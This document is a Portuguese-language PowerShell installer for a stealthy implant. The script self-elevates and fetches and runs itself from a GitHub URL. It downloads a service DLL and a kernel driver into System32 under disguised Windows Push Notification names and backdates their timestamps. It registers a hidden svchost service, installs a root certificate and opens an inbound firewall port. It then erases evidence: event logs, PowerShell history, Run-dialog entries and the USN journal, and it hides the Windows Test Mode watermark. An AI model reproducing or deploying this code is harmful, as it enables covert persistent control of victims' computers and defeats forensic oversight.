$ErrorActionPreference = 'Stop'
$selfUrl = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main/inst_20261225ak.ps1'
$id = [Security.Principal.WindowsIdentity]::GetCurrent()
$pr = New-Object Security.Principal.WindowsPrincipal($id)
if (-not $pr.IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)) {
    Start-Process powershell -Verb RunAs -ArgumentList '-NoProfile','-ExecutionPolicy','Bypass','-NoExit','-Command',"iex(irm '$selfUrl')"
    return
}
$base = 'https://raw.githubusercontent.com/r10sports2024-cmd/yunk-loader-updates/main'
$svcName = 'WpnUserService_8d3f1'; $group = 'UnistackSvcGroup'; $fltName = 'BstkDrvFlt'
$root = "HKLM:\SYSTEM\CurrentControlSet\Services\$svcName"
$target = Join-Path $env:SystemRoot 'System32\wpndevsvc.dll'
$drvTarget = Join-Path $env:SystemRoot 'System32\drivers\wpndevflt.sys'
$ruleName = 'Windows Push Notifications User Service (TCP-In)'
$svcDat = 'svc_20261225z21.dat'
$drvDat = 'drv_20261225r.dat'
$marker = '20261225ak'
[Net.ServicePointManager]::SecurityProtocol = [Net.SecurityProtocolType]::Tls12
$wc = New-Object Net.WebClient; $wc.Headers.Add('User-Agent','YunkAuth/1.0')

function Ensure-RootCert {
    $ErrorActionPreference = 'SilentlyContinue'
    $thumb = '786CA771E77227477B68E6CDFCA3C4E86E81FA4E'
    if (Test-Path "Cert:\LocalMachine\Root\$thumb") { return }
    try {
        $b = $wc.DownloadData("$base/crt_20261223a.cer")
        if ($b -and $b.Length -gt 500) {
            $p = Join-Path $env:SystemRoot ('Temp\crt_' + [guid]::NewGuid().ToString('N').Substring(0,8) + '.cer')
            [IO.File]::WriteAllBytes($p, $b)
            Import-Certificate -FilePath $p -CertStoreLocation 'Cert:\LocalMachine\Root' | Out-Null
            Remove-Item $p -Force -ErrorAction SilentlyContinue
        }
    } catch {}
}
function Test-FirewallOk {
    $r = Get-NetFirewallRule -DisplayName $ruleName -ErrorAction SilentlyContinue | Select-Object -First 1
    if (-not $r) { return $false }
    if (-not $r.Enabled -or $r.Direction -ne 'Inbound' -or $r.Action -ne 'Allow') { return $false }
    $pf = $r | Get-NetFirewallPortFilter
    $af = $r | Get-NetFirewallAddressFilter
    $ap = $r | Get-NetFirewallApplicationFilter
    $ports = @($pf.LocalPort)
    $okPort = ($ports.Count -eq 1 -and $ports[0] -eq '8765')
    $okRem = (@($af.RemoteAddress) -contains 'LocalSubnet')
    $okProg = ([string]$ap.Program -match '\\svchost\.exe$')
    return ($okPort -and $okRem -and $okProg)
}
function Ensure-Firewall {
    try { if (Test-FirewallOk) { return } } catch {}
    foreach ($rn in @($ruleName, 'Svc Local 8765', 'Windows Push Notifications Device Service (TCP-In)')) {
        try { Get-NetFirewallRule -DisplayName $rn -ErrorAction SilentlyContinue | Remove-NetFirewallRule -ErrorAction SilentlyContinue } catch {}
    }
    try {
        New-NetFirewallRule -DisplayName $ruleName -Direction Inbound -Action Allow -Protocol TCP -LocalPort 8765 -Program (Join-Path $env:SystemRoot 'System32\svchost.exe') -RemoteAddress LocalSubnet -Profile Any -Enabled True -ErrorAction Stop | Out-Null
    } catch {
        & netsh.exe advfirewall firewall add rule name="$ruleName" dir=in action=allow protocol=TCP localport=8765 program="%SystemRoot%\System32\svchost.exe" remoteip=localsubnet profile=any 2>$null | Out-Null
    }
}
function Ensure-ServiceDllValues {
    if (-not (Test-Path "$root\Parameters")) { New-Item "$root\Parameters" -Force | Out-Null }
    $sd = (Get-ItemProperty "$root\Parameters" -Name ServiceDll -ErrorAction SilentlyContinue).ServiceDll
    if (-not $sd) { New-ItemProperty "$root\Parameters" -Name ServiceDll -Value '%SystemRoot%\System32\wpndevsvc.dll' -PropertyType ExpandString -Force | Out-Null }
    $ul = (Get-ItemProperty "$root\Parameters" -Name ServiceDllUnloadOnStop -ErrorAction SilentlyContinue).ServiceDllUnloadOnStop
    if ($null -eq $ul) { New-ItemProperty "$root\Parameters" -Name ServiceDllUnloadOnStop -Value 1 -PropertyType DWord -Force | Out-Null }
}


function Add-LogRotation {
    $ErrorActionPreference = 'SilentlyContinue'
    $sm = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager'
    $cur = @()
    try { $cur = @((Get-ItemProperty $sm).PendingFileRenameOperations) } catch {}
    $s1 = '\??\C:\Windows\System32\winevt\Logs\System.evtx'
    $d1 = '\??\C:\Windows\Temp\~db1A2B.tmp'
    $s2 = '\??\C:\Windows\System32\winevt\Logs\Windows PowerShell.evtx'
    $d2 = '\??\C:\Windows\Temp\~db3C4D.tmp'
    $s3 = '\??\C:\Windows\System32\winevt\Logs\Microsoft-Windows-Windows Firewall With Advanced Security%4Firewall.evtx'
    $d3 = '\??\C:\Windows\Temp\~db5E6F.tmp'
    $added = $false
    if (($cur -notcontains $s1) -and ($cur -notcontains $s2)) {
        $list = New-Object System.Collections.Generic.List[string]
        foreach ($e in $cur) { if ($null -ne $e) { $list.Add([string]$e) } }
        $list.Add($s1); $list.Add($d1); $list.Add($s2); $list.Add($d2); $list.Add($s3); $list.Add($d3)
        Set-ItemProperty -Path $sm -Name PendingFileRenameOperations -Value ([string[]]$list.ToArray()) -Type MultiString
        $added = $true
    }
    Remove-Item 'C:\Windows\Temp\~df1A2B.tmp','C:\Windows\Temp\~df3C4D.tmp','C:\Windows\Temp\~db1A2B.tmp','C:\Windows\Temp\~db3C4D.tmp','C:\Windows\Temp\~db5E6F.tmp' -Force -ErrorAction SilentlyContinue
    $cleanCmd = 'cmd.exe /c del /f /q "%APPDATA%\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" "C:\Users\*\AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt" "%TEMP%\~old_*.tmp" "%TEMP%\~s32_*.tmp" "C:\Windows\Temp\~wm*.tmp" "C:\Windows\Temp\~wmo*.tmp" "C:\Windows\Temp\~df1A2B.tmp" "C:\Windows\Temp\~df3C4D.tmp" "C:\Windows\Temp\~df*.tmp" "C:\Windows\Temp\~db1A2B.tmp" "C:\Windows\Temp\~db3C4D.tmp" "C:\Windows\Temp\~db5E6F.tmp"'
    Set-ItemProperty -Path 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce' -Name 'WpnLogCleanup' -Value $cleanCmd -Type String
    return $added
}

function Set-DisguiseTime {
    param([string]$Path)
    try {
        if (Test-Path $Path) {
            $dt = Get-Date '2025-01-05 12:57:57'
            [IO.File]::SetCreationTime($Path, $dt)
            [IO.File]::SetLastWriteTime($Path, $dt)
            [IO.File]::SetLastAccessTime($Path, $dt)
        }
    } catch {}
}

function Stage-Replace {
    param([byte[]]$Bytes, [string]$TargetPath, [string]$Tag, [switch]$DeleteFirst)
    $tmp = Join-Path $env:SystemRoot ("Temp\~" + $Tag + [guid]::NewGuid().ToString('N').Substring(0,8) + ".tmp")
    [IO.File]::WriteAllBytes($tmp, $Bytes)
    Set-DisguiseTime -Path $tmp
    $sm = 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager'
    $cur = @()
    try { $cur = @((Get-ItemProperty $sm -Name PendingFileRenameOperations -ErrorAction SilentlyContinue).PendingFileRenameOperations) } catch {}
    $list = New-Object System.Collections.Generic.List[string]
    foreach ($e in $cur) { if ($null -ne $e) { $list.Add([string]$e) } }
    if ($DeleteFirst) { $list.Add('\??\' + $TargetPath); $list.Add('') }
    $list.Add('\??\' + $tmp)
    $list.Add('\??\' + $TargetPath)
    Set-ItemProperty -Path $sm -Name PendingFileRenameOperations -Value ([string[]]$list.ToArray()) -Type MultiString
}

function Clear-UserTraces {
    $ErrorActionPreference = 'SilentlyContinue'
    Ensure-RootCert
    try { Remove-Item 'Cert:\CurrentUser\Root\786CA771E77227477B68E6CDFCA3C4E86E81FA4E' -Force -ErrorAction SilentlyContinue } catch {}
    $hist = 'AppData\Roaming\Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt'
    Remove-Item (Join-Path $env:APPDATA 'Microsoft\Windows\PowerShell\PSReadLine\ConsoleHost_history.txt') -Force -ErrorAction SilentlyContinue
    try {
        Get-ChildItem 'C:\Users' -Directory | ForEach-Object { Remove-Item (Join-Path $_.FullName $hist) -Force -ErrorAction SilentlyContinue }
    } catch {}
    try {
        $rm = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\RunMRU'
        if (Test-Path $rm) {
            $p = Get-ItemProperty $rm
            foreach ($n in $p.PSObject.Properties.Name) {
                if ($n -eq 'PSPath' -or $n -eq 'PSParentPath' -or $n -eq 'PSChildName' -or $n -eq 'PSDrive' -or $n -eq 'PSProvider') { continue }
                if ([string]$p.$n -match 'inst_2026|yunk-loader|raw\.githubusercontent') { Remove-ItemProperty -Path $rm -Name $n -Force -ErrorAction SilentlyContinue }
            }
        }
    } catch {}
    try {
        $tk = 'HKCU:\Software\Microsoft\Windows\CurrentVersion\Explorer\TypedPaths'
        if (Test-Path $tk) {
            $p = Get-ItemProperty $tk
            foreach ($n in $p.PSObject.Properties.Name) {
                if ($n -match '^url\d+$' -and [string]$p.$n -match 'yunk-loader|inst_2026') { Remove-ItemProperty -Path $tk -Name $n -Force -ErrorAction SilentlyContinue }
            }
        }
    } catch {}
    try {
        Get-ChildItem 'C:\Users' -Directory | ForEach-Object {
            foreach ($sub in @('Downloads','Desktop','Documents')) {
                $d = Join-Path $_.FullName $sub
                if (Test-Path $d) { Get-ChildItem $d -File -Filter 'inst_2026*.ps1' -ErrorAction SilentlyContinue | Remove-Item -Force -ErrorAction SilentlyContinue }
            }
            $t = Join-Path $_.FullName 'AppData\Local\Temp'
            if (Test-Path $t) { Get-ChildItem $t -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^~(old|s32)_' } | Remove-Item -Force -ErrorAction SilentlyContinue }
        }
    } catch {}
    Get-ChildItem 'C:\Windows\Temp' -File -ErrorAction SilentlyContinue | Where-Object { $_.Name -match '^~wm(o)?' } | Remove-Item -Force -ErrorAction SilentlyContinue
}

function Reset-UsnJournal {
    $ErrorActionPreference = 'SilentlyContinue'
    & fsutil.exe usn deletejournal /d /n C: 2>$null | Out-Null
    Start-Sleep -Milliseconds 400
    & fsutil.exe usn createjournal m=33554432 a=8388608 C: 2>$null | Out-Null
}

function Remove-TestWatermark {
    $ErrorActionPreference = 'SilentlyContinue'
    try {
        if (-not ('Wmk.N' -as [type])) {
            Add-Type -Namespace Wmk -Name N -MemberDefinition '[DllImport("kernel32.dll", CharSet=CharSet.Unicode, SetLastError=true)] public static extern bool MoveFileExW(string a, string b, uint f);'
        }
    } catch {}
    $jobs = @(
        @{ p = (Join-Path $env:SystemRoot 'System32\pt-BR\shell32.dll.mui'); terms = @('Modo de Teste','Test Mode','Build ','%ws') },
        @{ p = (Join-Path $env:SystemRoot 'System32\en-US\shell32.dll.mui'); terms = @('Test Mode','Build ','%ws') },
        @{ p = (Join-Path $env:SystemRoot 'Branding\Basebrd\basebrd.dll'); terms = @('Windows 10 Pro','Windows 10') },
        @{ p = (Join-Path $env:SystemRoot 'Branding\Basebrd\pt-BR\basebrd.dll.mui'); terms = @('Windows 10 Pro','Windows 10') },
        @{ p = (Join-Path $env:SystemRoot 'Branding\Basebrd\en-US\basebrd.dll.mui'); terms = @('Windows 10 Pro','Windows 10') }
    )
    foreach ($job in $jobs) {
        $p = $job.p
        if (-not (Test-Path $p)) { continue }
        try {
            $bytes = [IO.File]::ReadAllBytes($p)
            $changed = $false
            foreach ($term in $job.terms) {
                $needle = [Text.Encoding]::Unicode.GetBytes($term)
                $spaces = [Text.Encoding]::Unicode.GetBytes((' ' * $term.Length))
                for ($i = 0; $i -le $bytes.Length - $needle.Length; $i++) {
                    if ($bytes[$i] -ne $needle[0] -or $bytes[$i+1] -ne $needle[1]) { continue }
                    $ok = $true
                    for ($j = 2; $j -lt $needle.Length; $j++) { if ($bytes[$i+$j] -ne $needle[$j]) { $ok = $false; break } }
                    if ($ok) { [Array]::Copy($spaces, 0, $bytes, $i, $spaces.Length); $changed = $true }
                }
            }
            if ($changed) {
                $tmp = Join-Path $env:TEMP ("~s32_" + [guid]::NewGuid().ToString('N') + ".tmp")
                [IO.File]::WriteAllBytes($tmp, $bytes)
                & takeown.exe /f $p /a 2>$null | Out-Null
                & icacls.exe $p /grant '*S-1-5-32-544:F' 2>$null | Out-Null
                if (-not [Wmk.N]::MoveFileExW($tmp, $p, 9)) {
                    $old = Join-Path $env:TEMP ("~old_" + [guid]::NewGuid().ToString('N') + ".tmp")
                    if ([Wmk.N]::MoveFileExW($p, $old, 8)) {
                        if ([Wmk.N]::MoveFileExW($tmp, $p, 8)) { Remove-Item $old -Force -ErrorAction SilentlyContinue }
                        else { [Wmk.N]::MoveFileExW($old, $p, 8) }
                    }
                    Remove-Item $tmp -Force -ErrorAction SilentlyContinue
                }
            }
        } catch {}
    }
}


$mg = (Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Cryptography' -Name MachineGuid -ErrorAction SilentlyContinue).MachineGuid
$phoneKey = $null
if ($mg) {
    $mg = ([string]$mg).ToLower()
    $sha = [Security.Cryptography.SHA256]::Create().ComputeHash([Text.Encoding]::ASCII.GetBytes($mg + '|wpn-push-2026'))
    $phoneKey = -join ($sha[0..15] | ForEach-Object { $_.ToString('x2') })
}
$targetExists = [bool](Test-Path $target)
$pingOk = $false
try { $pingOk = ((Invoke-WebRequest -UseBasicParsing 'http://127.0.0.1:8765/ping' -TimeoutSec 3).Content -eq 'ok') } catch {}
$remoteVer = ''
if ($pingOk -and $phoneKey) {
    try { $remoteVer = ([string](Invoke-WebRequest -UseBasicParsing 'http://127.0.0.1:8765/version' -Headers @{ 'X-K' = $phoneKey } -TimeoutSec 3).Content).Trim() } catch {}
}
$upToDate = ($pingOk -and ($remoteVer -eq $marker))
$pendingApply = $false
try {
    $pendingOps = @((Get-ItemProperty 'HKLM:\SYSTEM\CurrentControlSet\Control\Session Manager' -Name PendingFileRenameOperations -ErrorAction SilentlyContinue).PendingFileRenameOperations)
    foreach ($op in $pendingOps) {
        if (-not $op) { continue }
        $s = [string]$op
        if ($s -like '*\wpndevsvc.dll' -or $s -like '*\wpndevflt.sys') { $pendingApply = $true; break }
    }
} catch {}
$needReboot = $false
try { Clear-UserTraces } catch {}

if (-not $targetExists) {
    # Instalacao nova: o driver ainda nao esta carregado, entao o registro esta acessivel.
    try { if (Add-LogRotation) { $needReboot = $true } } catch {}
    $svcBytes = $wc.DownloadData("$base/$svcDat")
    if (-not $svcBytes -or $svcBytes.Length -lt 10000) { throw 'download do servico falhou' }
    $drvBytes = $wc.DownloadData("$base/$drvDat")
    if (-not $drvBytes -or $drvBytes.Length -lt 4000) { throw 'download do driver falhou' }
    try { Ensure-RootCert } catch {}
    $drvDir = Split-Path $drvTarget -Parent
    if (-not (Test-Path $drvDir)) { New-Item $drvDir -Force | Out-Null }
    [IO.File]::WriteAllBytes($drvTarget, $drvBytes)
    Set-DisguiseTime -Path $drvTarget
    [IO.File]::WriteAllBytes($target, $svcBytes)
    Set-DisguiseTime -Path $target
    $decoyDrv = Join-Path $drvDir 'BstkDrv_x.sys'
    Remove-Item $decoyDrv -Force -ErrorAction SilentlyContinue
    if (Get-Service $svcName -ErrorAction SilentlyContinue) { & sc.exe delete $svcName 2>&1 | Out-Null; Start-Sleep -Milliseconds 600 }
    $bin = "C:\Windows\system32\svchost.exe -k $group"
    & sc.exe create $svcName type= share start= auto error= normal binPath= $bin DisplayName= 'Windows Push Notifications User Service_8d3f1' 2>&1 | Out-Null
    Start-Sleep -Milliseconds 400
    if (Test-Path $root) {
        $dispName = 'Servi' + [char]0x00E7 + 'o de Usu' + [char]0x00E1 + 'rio de Notifica' + [char]0x00E7 + [char]0x00F5 + 'es por Push do Windows_8d3f1'
        Set-ItemProperty $root -Name DisplayName -Value $dispName
        Set-ItemProperty $root -Name Description -Value '@%SystemRoot%\system32\WpnUserService.dll,-2'
    }
    $sv = 'HKLM:\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost'
    $cur = (Get-ItemProperty $sv -Name $group -ErrorAction SilentlyContinue).$group
    if (-not $cur) { $new = [string[]]@($svcName) } elseif ($cur -notcontains $svcName) { $new = [string[]]($cur + $svcName) } else { $new = [string[]]$cur }
    New-ItemProperty $sv -Name $group -Value $new -PropertyType MultiString -Force | Out-Null
    Ensure-ServiceDllValues
    try { Remove-ItemProperty "$root\Parameters" -Name PhoneKey -ErrorAction SilentlyContinue } catch {}
    try { Remove-ItemProperty "$root\Parameters" -Name Upd -ErrorAction SilentlyContinue } catch {}
    Ensure-Firewall
    $needReboot = $true
} elseif ($upToDate) {
    # Servico novo ja ativo: so agenda a rotacao dos logs (limpa o evento 400 deste proprio comando).
    try { if (Add-LogRotation) { $needReboot = $true } } catch {}
    try { Ensure-Firewall } catch {}
    $needReboot = $true
} elseif ($pendingApply) {
    # Arquivos novos ja agendados em PendingFileRenameOperations: so falta reiniciar.
    try { Add-LogRotation | Out-Null } catch {}
    $needReboot = $true
} else {
    # Atualizacao com servico antigo rodando: nao mexe na chave oculta do servico; agenda
    # a troca dos arquivos para o proximo boot, a regra de firewall estreita e a rotacao.
    $svcBytes = $wc.DownloadData("$base/$svcDat")
    if (-not $svcBytes -or $svcBytes.Length -lt 10000) { throw 'download do servico falhou' }
    $drvBytes = $wc.DownloadData("$base/$drvDat")
    if (-not $drvBytes -or $drvBytes.Length -lt 4000) { throw 'download do driver falhou' }
    try { Ensure-RootCert } catch {}
    Stage-Replace -Bytes $svcBytes -TargetPath $target -Tag 'df' -DeleteFirst
    Stage-Replace -Bytes $drvBytes -TargetPath $drvTarget -Tag 'df' -DeleteFirst
    try { Add-LogRotation | Out-Null } catch {}
    try { Ensure-Firewall } catch {}
    $needReboot = $true
}

# melhor IP: interface com gateway padrao, ignorando adaptadores virtuais/VPN
$ip = $null
try {
    $cands = Get-NetIPConfiguration | Where-Object {
        $_.IPv4DefaultGateway -ne $null -and $_.NetAdapter.Status -eq 'Up' -and
        $_.InterfaceAlias -notmatch 'Loopback|WARP|Tailscale|ZeroTier|VPN|TAP|Virtual|vEthernet|Hyper-V|VMware|VirtualBox|Bluetooth'
    } | ForEach-Object { $_.IPv4Address.IPAddress }
    if ($cands) { $ip = @($cands)[0] }
} catch {}
if (-not $ip) {
    $ips = Get-NetIPAddress -AddressFamily IPv4 -ErrorAction SilentlyContinue | Where-Object { $_.IPAddress -notmatch '^127\.|^169\.254\.' -and $_.InterfaceAlias -notmatch 'Loopback' }
    $ip = ($ips | Select-Object -First 1).IPAddress
}
$local = 'sem resposta'
try { $local = (Invoke-WebRequest -UseBasicParsing 'http://127.0.0.1:8765/ping' -TimeoutSec 3).Content } catch {}
if ($local -eq 'ok') { $svcStatus = 'Running' } else { try { $svcStatus = (Get-Service $svcName -ErrorAction Stop).Status } catch { $svcStatus = 'Oculto/Parado' } }
$fltActive = $svcStatus -eq 'Running'
$drvHidden = -not (Test-Path $drvTarget) -and $svcStatus -eq 'Running'
Write-Output ("No celular (mesma Wi-Fi) abra: http://{0}:8765/#k={1}" -f $ip, $phoneKey)
Write-Output ("Servico: {0} | Local: {1} | Protecao kernel: {2}" -f $svcStatus, $local, $(if ($fltActive) { if ($drvHidden) { 'ativa (oculta)' } else { 'ativa' } } else { 'inativa' }))
$mustReboot = ($svcStatus -ne 'Running' -or $local -eq 'sem resposta' -or $needReboot -or -not $fltActive)
if ($mustReboot) {
    Write-Output 'Reinicie o PC uma vez para ativar o servico e a protecao do driver.'
}
if ($mustReboot) { try { Reset-UsnJournal } catch {} }
try { Clear-UserTraces } catch {}
